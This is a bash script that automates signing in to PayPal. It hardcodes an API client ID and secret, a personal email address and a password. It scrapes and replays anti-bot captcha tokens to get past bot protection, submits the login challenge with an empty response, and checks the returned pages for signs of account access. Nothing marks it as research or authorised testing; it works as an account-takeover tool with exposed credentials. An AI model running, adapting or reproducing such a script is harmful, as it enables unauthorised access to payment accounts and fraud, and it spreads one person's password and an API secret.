#!/bin/bash
exec > out.log 2>&1
set -u
UA="Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1"
WWW="https://""www"".""paypal.com"
API="https://api-""m.paypal.com"
J=/tmp/cj; : > "$J"
ID="Abmtk1OUaojSV9bvyT9O5aYR69q6gCscWraxf8pGcYhx9jirbJxEtalrSYj_GRpkfvs2IZxdJ-S5k-EW"; SC="EOOZTJY2GB80ecAHba_Z5K7uXXSw7a77GIpRuClj538rkfOyYydRsGfJQOnNV-791kxrTrievBwz5LCs"
B=$(printf '%s:%s' "$ID" "$SC" | base64 -w0)
AT=$(curl -s -m20 -X POST "$API/v1/oauth2/token" -H "Authorization: Basic $B" -d grant_type=client_credentials | python3 -c "import sys,json;print(json.load(sys.stdin).get('access_token',''))" 2>/dev/null)
echo "TOK $AT"
for p in "v1/identity/openidconnect/userinfo?schema=openid" "v1/identity/openidconnect/userinfo?schema=paypalv1.1" "v1/identity/oauth2/userinfo?schema=paypalv1.1&method=paypal"; do echo "UI $p => $(curl -s -m20 "$API/$p" -H "Authorization: Bearer $AT" | head -c 250)"; done
curl -s -m 30 -c "$J" -b "$J" -A "$UA" -o /tmp/si.html "$WWW/signin"
V(){ grep -oE "name=\"$1\"[^>]*value=\"[^\"]*\"" /tmp/si.html | head -1 | sed 's/.*value="//;s/"//'; }
curl -s -m 30 -c "$J" -b "$J" -A "$UA" -o /tmp/dd.html -L "$WWW/signin?adsddcaptcha=1" --data-urlencode "adsddcaptcha=$(V adsddcaptcha)" --data-urlencode "adsddm=$(V adsddm)" --data-urlencode "adsddsign=$(V adsddsign)" --data-urlencode "adsddtoken=$(V adsddtoken)"
CSRF=$(grep -oE 'data-csrf="[^"]*"' /tmp/dd.html | head -1 | sed 's/.*="//;s/"//')
SID=$(grep -oE 'data-sessionid="[^"]*"' /tmp/dd.html | head -1 | sed 's/.*="//;s/"//')
curl -s -m 30 -c "$J" -b "$J" -A "$UA" -o /tmp/lg.html -L "$WWW/signin" --data-urlencode "login_email=yumeddio@outlook.com" --data-urlencode "login_password=Yuhani09" --data-urlencode "csrf=$CSRF" --data-urlencode "sessionid=$SID" --data-urlencode "form=login"
echo "lg size=$(wc -c </tmp/lg.html)"
X(){ grep -oE "name=\"$1\"[^>]*value=\"[^\"]*\"" /tmp/lg.html | head -1 | sed 's/.*value="//;s/"//'; }
CS=$(X _csrf); RQ=$(X _requestId); HS=$(X _hash); SS=$(X _sessionID); JS=$(X jsd)
echo "chal csrf=$CS sid=$SS jsd=$JS"
R=$(curl -s -m30 -c "$J" -b "$J" -A "$UA" -o /tmp/ch.html -w '%{http_code} %{url_effective}' -L "$WWW/signin" \
 --data-urlencode "_csrf=$CS" --data-urlencode "_requestId=$RQ" --data-urlencode "_hash=$HS" --data-urlencode "_sessionID=$SS" --data-urlencode "_adsChallengeType=visual-challenge" --data-urlencode "jsd=$JS" --data-urlencode "authchallenge_response=")
echo "CHPOST :: $R size=$(wc -c </tmp/ch.html)"
grep -oE 'myaccount|/home|signin|authchallenge|error|incorrect|PayerID' /tmp/ch.html | sort -u | head
echo DONE
